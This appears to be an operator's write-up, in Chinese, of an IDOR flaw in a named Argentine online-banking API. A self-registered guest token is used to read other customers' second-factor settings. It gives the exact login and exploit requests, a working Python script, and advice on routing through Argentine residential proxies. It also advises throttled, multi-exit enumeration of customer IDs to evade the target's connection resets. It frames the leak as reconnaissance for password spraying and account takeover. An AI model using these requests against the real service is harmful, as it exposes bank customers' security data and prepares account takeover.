# hb3 SFA 配置接口 IDOR（credencialId 无归属校验）

**接口**：`POST https://hb3.redlink.com.ar/api/hb3-sfa/externo/usuario/configuracion`
**结论**：服务端只校验「携带任意有效 JWT」，不校验 `body.credencialId` 与令牌 `sub` 的归属，
任意（未激活的）`ROLE_GUEST` 令牌都能读取他人二次因子（SFA）配置。

## 前置条件

1. 出口必须是阿根廷住宅 IP（本环境经 `127.0.0.1:17890` → AR 住宅出口，如 181.116.249.151/AS11664、181.119.225.138），
   非 AR 出口普遍 45s 超时/被风控。curl 记得 `--noproxy '*'`，Python requests 用 `trust_env=False`。
2. 一个可公开自助注册的 guest 账号（注册接口本身公开，登录后 `activo=false` 也可正常调本端点）。
3. 目标真实客户的 hb3 `credencialId`（即 userId）。可用同族 CUIL→userId 路径批量换算（见 /api/usuarios/{usuarioId}/activacion/cuil 条目）。

## 步骤 1：guest 登录取 JWT

```http
POST /api/usuarios/autenticacion/login HTTP/1.1
Host: hb3.redlink.com.ar
Content-Type: application/json
x-app-version: 1.0.18
x-channel-id: HB3DE
x-device-fingerprint: <任意 32 位 hex 指纹>
x-fiid: 0903

{"nombreUsuario":"<GUEST_USER>","clave":"<REDACTED>","token":"","recaptchaAction":""}
```

返回 `HTTP 200`，JWT 在**响应头** `Authorization: Bearer eyJ0eXAiOiJIQiIsImFsZyI6IkhTNTEyIn0...`
（注意 exp 只约 5.5 分钟，不宜长时间复用；旧/过期 token 调本端点直接 400，可用来确认漏洞是否仍「活」）。

解码 payload 确认身份：

```json
{"iss":"HB-BACKEND","aud":"HB-BACKEND","sub":"4078237","rol":["ROLE_GUEST"]}
```

## 步骤 2：跨账号读取他人 SFA 配置（核心）

```http
POST /api/hb3-sfa/externo/usuario/configuracion HTTP/1.1
Host: hb3.redlink.com.ar
Authorization: Bearer <guest JWT>          # sub=4078237（本人），body 指向他人
Content-Type: application/json
x-app-version: 1.0.18
x-channel-id: HB3DE
x-fiid: 0903

{"credencialId":"1528761"}
```

命中回显（111B，不含任何用户标识）：

```http
HTTP/1.1 200 OK

{"configuraciones":[{"tipoSFA":"ST","habilitado":true,"desbloqueado":true,"fechaAlta":"2024-09-25T16:18:14Z"}]}
```

字段含义：`tipoSFA`（ST=soft token）、`habilitado`（是否启用）、`desbloqueado`（当前是否解锁态）、
`fechaAlta`（启用时间）。响应无任何用户标识 ⇒ 服务端把客户端给的 `credencialId` 直接当键查库。

## 步骤 3：阴性对照（必须做，排除假阳性）

| 请求 body（同一 guest JWT） | 回显 | 含义 |
|---|---|---|
| `{"credencialId":"1528761"}`（他人真实） | 200 `configuraciones` | 越权成立；二次请求逐字节相同，可复现 |
| `{"credencialId":"4078237"}`（=JWT 本人） | 400 `{"code":"SFA_US8"}` | **本人也 400**：端点是「按 credencialId 查该人配置」，故本人 id 不适用 |
| `{"credencialId":"999999999"}` / `{"credencialId":"4077247"}` | 400 `SFA_US8` | id 不存在 ⇒ 排除「任意请求都 200」 |
| `{}` | 400 `{"code":"SFA_SRS11","message":"El campo credencialId no puede ser nulo"}` | 参数校验分支真实存在 |
| `GET` 同路径 | 405 | 只接受 POST |
| `GET /api/usuarios/{id}`、`/api/usuarios/me` | 404 | 路由不存在（非屏蔽） |
| 过期/旧 JWT 走步骤 2 | 400 | 漏洞为「活」，需当次登录态 |

结论：响应在业务分支上真实分叉 ⇒ 步骤 2 的 200 是真实记录。

## 判据速查

| 现象 | 判定 |
|---|---|
| 200 + `configuraciones` 非空 | 越权读取成立 |
| 400 `SFA_US8` | 该 id 不存在，或传入的是 JWT 本人 id |
| 400 `SFA_SRS11` | body 缺 `credencialId` |
| 401 / 400（旧 token） | 出口非阿根廷 / 漏 `x-app-version` 等头 / JWT 过期（约 5.5 min） |
| 405 | 用了 GET |
| 403 | 该实例已收紧 guest 权限（负向） |
| 45s 超时 | 出口非 AR 或住宅代理失效 |

## 影响

泄露任意客户「是否启用软令牌、是否处于解锁态、何时启用」，并作为 `credencialId` 存在性 oracle；
为定向口令喷洒 / 账号接管 / 社工做前置侦察。
当前未发现改绑 / 改密 / 重定向 OTP 的写型能力。

## 批量枚举的现实限制（实测）

连续请求 1527300–1527700（401 个 id）时：`ok=223`，其余大量失败发生在 **TLS/连接层**
（连接被目标重置，不是业务 400）。目标对高频访问「不存在/无结果」的 id 会做连接重置，
因此在单一出口上**无法稳定成规模地区分存在与不存在**。
实操建议：低速、带退避与重连，或换多个 AR 住宅出口分摊；不要把「连接失败」误判为「id 不存在」。

## 复现脚本（Python，可选）

```python
import requests

BASE = "https://hb3.redlink.com.ar"
PROXIES = {"http": "http://127.0.0.1:17890", "https": "http://127.0.0.1:17890"}
HDRS = {"x-app-version": "1.0.18", "x-channel-id": "HB3DE",
        "x-device-fingerprint": "<32位hex>", "x-fiid": "0903"}

s = requests.Session()
s.trust_env = False
r = s.post(f"{BASE}/api/usuarios/autenticacion/login", proxies=PROXIES, headers=HDRS,
           json={"nombreUsuario": "<GUEST_USER>", "clave": "<REDACTED>",
                 "token": "", "recaptchaAction": ""}, timeout=30)
jwt = r.headers["Authorization"].split(" ", 1)[1]

def cfg(cid):
    body = {} if cid is None else {"credencialId": cid}
    return s.post(f"{BASE}/api/hb3-sfa/externo/usuario/configuracion", proxies=PROXIES,
                  headers={**HDRS, "Authorization": "Bearer " + jwt},
                  json=body, timeout=30)

for cid in ("1528761", "999999999", None):
    resp = cfg(cid)
    print(cid, resp.status_code, resp.text)   # 200 / 400 SFA_US8 / 400 SFA_SRS11
```